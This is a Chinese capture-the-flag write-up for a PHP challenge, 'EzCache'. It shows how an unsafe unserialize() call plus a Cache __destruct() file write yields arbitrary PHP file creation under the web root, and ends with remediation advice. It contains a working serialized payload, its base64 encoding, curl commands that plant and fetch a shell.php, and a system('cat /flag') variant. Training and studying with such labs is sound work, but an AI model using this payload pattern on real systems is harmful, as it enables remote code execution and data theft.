# EzCache · WriteUp

> 难度：简单 · 类型：Web / PHP 代码审计 · 考点：`unserialize()` 反序列化 + 魔术方法
> 目标：`http://<题目地址>` · 每队独立容器 · flag 在容器内 `/flag`

## 0. 一句话结论

`index.php` 把用户输入直接交给了 `unserialize()`，而项目里唯一的类 `Cache`
在 `__destruct()` 里用两个 **public** 属性拼出文件路径并写入。缓存目录又正好在
Apache 的文档根下，所以一个序列化对象 = 任意 PHP 文件写入 = 读 `/flag`。

## 1. 信息收集

打开题目，页面顶部直接把 `index.php` 的全部源码打出来了：

```
index.php
---------
<?php
define('CACHE_DIR', '/var/www/html/cache/');
require __DIR__ . '/lib/Cache.php';          // <- 关键：被 require 的那个文件
$cache = unserialize(base64_decode($_GET['data']));
...
```

往下一行是输入框（`?data=`），再下面两行事实：缓存目录
`/var/www/html/cache/`、flag 在 `/flag`。

源码里没给的 `lib/Cache.php` 不用猜：同路径直接访问就会原样返回源码
（Apache 对这个文件关掉了 PHP 解析，强制 `text/plain`）：

```bash
curl http://<题目地址>/lib/Cache.php
```

## 2. 源码审计

### 2.1 入口

```php
define('CACHE_DIR', getenv('CACHE_DIR') ?: '/var/www/html/cache/');
require __DIR__ . '/lib/Cache.php';

if (isset($_GET['data'])) {
    $raw = base64_decode((string)$_GET['data'], true);

    if ($raw === false || strlen($raw) > 2048) {
        $msg = 'invalid base64';
    } else {
        $cache = @unserialize($raw);
        $msg = $cache instanceof Cache ? 'cache warmed' : 'not a Cache object';
    }
}
```

三个要点：

1. 输入 `$_GET['data']` 先 base64 decode，再 `unserialize()`；
2. **没有 `allowed_classes` 限制**，任何已定义类都能被实例化；
3. 代码从不调用对象的方法，但对象销毁时 `__destruct()` 会自动执行。

### 2.2 gadget

```php
class Cache
{
    /** @var string entry name, without extension */
    public $key = 'default';

    /** @var string bytes to store */
    public $value = '';

    public function __destruct()
    {
        $path = CACHE_DIR . $this->key . '.php';
        @file_put_contents($path, $this->value);
    }
}
```

审计结论：

| 观察 | 含义 |
| --- | --- |
| `$key` / `$value` 都是 `public` | 序列化时可以直接赋值，完全可控 |
| `__destruct()` 在请求结束时执行 | 不需要调用任何方法，一次请求就触发 |
| 路径 = `CACHE_DIR . $key . '.php'` | 文件名可控，后缀被强制为 `.php` |
| `CACHE_DIR = /var/www/html/cache/` | **在 Apache 文档根目录内**，写进去的 php 可以直接访问 |
| 没有任何过滤 / 校验 | 不限制内容，`<?php` 随便写 |

## 3. 构造 payload

需要实例化 `Cache`，把 `key` 设成 `shell`、`value` 设成一段 PHP 代码。

PHP 序列化格式（`O:<类名长度>:"<类名>":<属性个数>:{ <键><值>... }`）：

| 属性 | 值 | 字节数 |
| --- | --- | --- |
| `key` | `shell` | 5 |
| `value` | `<?php echo file_get_contents('/flag');` | 38 |

```php
O:5:"Cache":2:{s:3:"key";s:5:"shell";s:5:"value";s:38:"<?php echo file_get_contents('/flag');";}
```

> ⚠️ `s:<长度>` 里的长度按**字节**算（不是字符数）。手工改内容时这里最容易翻车：
> 长度不对，`unserialize()` 会直接返回 `false`，页面提示 `not a Cache object`。

base64 之后（128 字符）：

```
Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9
```

## 4. 打过去

```bash
BASE=http://<题目地址>
PAYLOAD='Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9'

# 1) 触发反序列化；__destruct() 在响应结束时写出 /var/www/html/cache/shell.php
curl -s "$BASE/?data=$PAYLOAD"
# -> cache warmed

# 2) 访问落地的 php
curl -s "$BASE/cache/shell.php"
# -> flag{xxxxxxxx}
```

或者用仓库里的脚本（自动算长度、自动两跳）：

```bash
python3 exploit/solve.py --url http://<题目地址>
```

想换成命令执行版也行，把 `value` 换成：

```php
<?php system('cat /flag');
```

对应长度 26，序列化后同样丢进 `?data=`，然后访问 `/cache/shell.php`。

## 5. flag 从哪来

容器启动时 `docker-entrypoint.sh` 会把平台下发的动态 flag 写进容器：

```sh
printf '%s\n' "$GZCTF_FLAG" > /flag
chmod 0444 /flag
```

`0444` 是全局可读，Web 进程（`www-data`）直接能读，不需要提权。
每个队伍拿到的 `GZCTF_FLAG` 不同，所以写出来的 `shell.php` 读到的 flag 也不同。

## 6. 为什么这么设计算"简单题"

完整的攻击面只有两个观察点：

1. **危险函数**：`unserialize()` 处理用户输入且不限类；
2. **魔术方法**：`__destruct()` 把两个可控属性拼成写入路径。

没有 POP 链、没有属性污染绕过、没有任何过滤规则要绕——只要读懂 20 行代码。
真正的新手坑只有两个：序列化的字节长度，以及"php 文件必须写到能访问的目录"。

## 7. 修复建议

```php
// 1) 根本方案：不要反序列化用户输入
$cache = json_decode($raw, true, 512, JSON_THROW_ON_ERROR);

// 2) 必须用时，限制类 + 校验落地路径 + 拒绝 php 内容
$cache = unserialize($raw, ['allowed_classes' => [Cache::class]]);
$name  = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$cache->key);
$path  = realpath(CACHE_DIR) . '/' . $name . '.cache';
if (preg_match('/<\?/i', (string)$cache->value)) {
    return;                     // 拒绝，而不是"过滤后继续写"
}
file_put_contents($path, $cache->value, LOCK_EX);
```

```php
// 3) 架构层面：缓存目录移出文档根，或改存数据库/对象存储
define('CACHE_DIR', '/var/cache/ezcache/');
```

## 8. 踩坑记录

| 现象 | 原因 |
| --- | --- |
| 页面提示 `not a Cache object` | 序列化字符串长度写错（按字符而非字节），或类名/属性名拼错 |
| `?data=` 提示 `invalid base64` | payload 里有 `+` `/` `=`，URL 里没做 urlencode |
| 写入成功但 `/cache/shell.php` 404 | `key` 里带了 `/` 或 `..`，实际落到了别的路径；直接看 `key` 是否只有文件名 |
| 访问 php 返回源码 | 扩展名不是 `.php`（后缀被代码强制拼成 `.php`，一般不会遇到） |
| 短标签 `<?=` 不执行 | 镜像里 `short_open_tag=Off`，用完整 `<?php` |

---

出题人信息：镜像 `ghcr.io/dez-eng/ezcache:v2`（`php:8.1-apache`），端口 80，
flag 由 GZCTF 动态生成并通过 `GZCTF_FLAG` 注入。